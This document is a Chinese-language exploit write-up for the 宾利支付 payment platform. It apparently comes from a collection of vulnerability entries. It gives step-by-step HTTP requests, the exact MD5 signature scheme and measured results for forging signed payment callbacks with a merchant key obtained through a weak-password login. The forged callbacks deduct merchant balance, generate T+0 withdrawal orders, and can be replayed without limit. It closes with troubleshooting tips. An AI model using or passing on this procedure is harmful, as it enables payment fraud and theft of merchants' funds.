# 宾利支付 Pay_Charges_notify 伪造带签回调 → 真实资金动作（扣余额 + T+0 提现单生成）

## 前置条件
1. 商户号（本例 10001）与其**真实 MD5key**（获取路径：商户面板 agent_Channel_Apikey，见条目 binlizf-merchant-login-weak-password-*；本例 key 形如 32 位小写，入库时脱敏为 <REDACTED_MD5KEY>）。
2. 签名算法：对参数 ksort 后按 `k=v` 以 `&` 拼接，末尾追加 `&key=<MD5KEY>`，取 **大写 MD5** 作为 sign。
3. 商户面板会话（用于验证余额与提现列表变化；本例弱口令登录，密码脱敏 <REDACTED>）。

## 步骤 1：双向验证 key 线上有效（key oracle）
POST /Pay_Trade_query.html
```
pay_memberid=<商户号>&pay_orderid=<已有单号>&pay_md5sign=<同算法复算>
```
判据：200，body 含 trade_state / amount / 服务端自签 sign；本地用同 key 复算响应 sign 应 MATCH。
实测：`{"amount":"100.0000","trade_state":"NOTPAY","sign":"<32位>"}`，本地复算一致 → key 双向有效。

## 步骤 2：伪造异步 notify（核心利用）
POST /Pay_Charges_notify.html，urlencode body：
```
memberid=<商户号>&orderid=<任意单号>&amount=100.0000&datetime=<now YYYY-MM-DD HH:MM:SS>&transaction_id=TX<任意>&returncode=00&sign=<ksort(amount&datetime&memberid&orderid&returncode&transaction_id&key=MD5KEY)大写MD5>
```
判据（三分对照）：
- returncode=00 + 正确签名 → 200 body=`ok`（2B）→ 回调被正式受理；
- returncode=98 + 正确签名 → 200 空 body（0B）；
- 错签/无签 → 200 空 body。
注意：非存在订单号 + 正确签名同样回 ok —— "ok" 本身只证明验签+returncode 双条件通过，**资金是否动作必须看步骤 3/4**，别只看 ok 就下结论（早期同口曾被误判为无条件 ack）。

## 步骤 3：验证余额被真实扣减
登录商户面板后 GET /agent_Index_main.html，解析 MAIN 余额数字。
实测：基线 39056.3900 → 38850.3900（-206.00 = 2 × (100+3 手续费)），每受理一笔扣 103.00。
⚠️ **同单重放不幂等**：同一订单号多次重放，每次均被受理并再扣一笔 103.00 —— 持续重放会持续扣减商户可提现余额。

## 步骤 4：验证 T+0 提现单自动生成
GET /index.php?m=User&c=Withdrawal&a=index&rows=1000&status=0（带商户会话）
判据：出现当日新增 T+0 待打款提现单，金额=回调 amount、手续费 3 元、状态"未处理"、收款卡取商户在档卡号。
实测：2026-11-13 22:26:54 / 22:28:25 / 22:29:39 三笔 T+0 单，100.0000 元 / 手续费 3.0000 元 / 到账 100.0000 元 / 未处理。

## 结果边界（判读口径）
- 订单状态表（Pay_Trade_query trade_state、订单 77 面板）**不翻转**，成功时间为 1970-01-01 —— 资金动作只体现在余额与提现单，不在订单面板。
- 资金下发链已打通到"待打款出款单生成"；出款是否最终落地取决于后台/代付审批环节（另见 agent/dfPassBatch 条目）。

## 失败常见原因
- key 取错（须用支付密码从 agent_Channel_Apikey 取真实 MD5KEY，非通道显示页）；
- 签名拼串字段集不对（notify 与 query 的参与字段不同：notify 是 amount/datetime/memberid/orderid/returncode/transaction_id）；
- MD5 未转大写；
- datetime 格式不对（YYYY-MM-DD HH:MM:SS）；
- 以为订单面板没变就没生效——必须查余额与提现单。